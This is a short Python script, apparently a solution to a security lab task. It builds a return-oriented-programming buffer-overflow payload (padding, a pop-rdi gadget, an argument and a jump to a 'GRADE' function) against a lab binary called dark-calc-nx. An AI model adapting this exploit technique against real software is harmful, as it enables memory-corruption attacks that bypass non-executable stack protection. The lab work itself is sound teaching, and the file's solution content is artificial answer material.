#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
import struct
import os

OFFSET = 24
POP_RDI = 0x401a33
GRADE = 0x401978
RET = 0x401a34

payload  = b"A" * OFFSET
payload += struct.pack("<Q", POP_RDI)
payload += struct.pack("<Q", 4)
payload += struct.pack("<Q", RET)
payload += struct.pack("<Q", GRADE)

sys.stdout.buffer.write(payload)
